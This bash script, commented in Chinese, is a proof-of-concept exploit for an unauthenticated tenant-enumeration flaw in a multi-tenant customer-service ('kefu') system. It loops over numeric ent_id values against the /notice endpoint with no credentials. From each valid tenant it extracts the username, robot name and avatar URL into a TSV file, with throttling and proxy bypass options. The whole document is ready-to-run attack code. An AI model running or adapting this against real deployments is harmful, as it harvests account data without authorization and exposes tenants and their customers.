#!/usr/bin/env bash
# 多租户客服系统 /notice?ent_id=N 未授权租户遍历
# 用法: bash kefu_notice_ent_id_enum.sh https://<KEFU_HOST> [start] [end] [delay]
# 前置: 不需要任何 Cookie / Token；--noproxy '*' 避免本机 HTTP 代理污染结果
set -u

BASE="${1:?usage: $0 https://<KEFU_HOST> [start] [end] [delay]}"
START="${2:-1}"
END="${3:-60}"
DELAY="${4:-0.3}"
OUT="kefu_notice_tenants.tsv"

: > "$OUT"
hit=0; miss=0

for id in $(seq "$START" "$END"); do
  body=$(curl -sk --noproxy '*' --max-time 15 "$BASE/notice?ent_id=$id")
  code=$(printf '%s' "$body" | sed -n 's/.*"code":\([0-9-]*\).*/\1/p' | head -1)
  if [ "$code" = "200" ]; then
    # 只抽关键字段: username / robotName / avatar
    user=$(printf '%s' "$body" | sed -n 's/.*"username":"\([^"]*\)".*/\1/p' | head -1)
    robot=$(printf '%s' "$body" | sed -n 's/.*"robotName":"\([^"]*\)".*/\1/p' | head -1)
    avatar=$(printf '%s' "$body" | sed -n 's/.*"avatar":"\([^"]*\)".*/\1/p' | head -1)
    echo -e "${id}\t200\t${user}\t${robot}\t${avatar}" | tee -a "$OUT"
    hit=$((hit+1))
  else
    echo "# ent_id=${id} code=${code:-<no-json>}" >&2
    miss=$((miss+1))
  fi
  sleep "$DELAY"
done

echo "== 有效租户 ${hit} / 无效 ${miss}，明细见 ${OUT}" >&2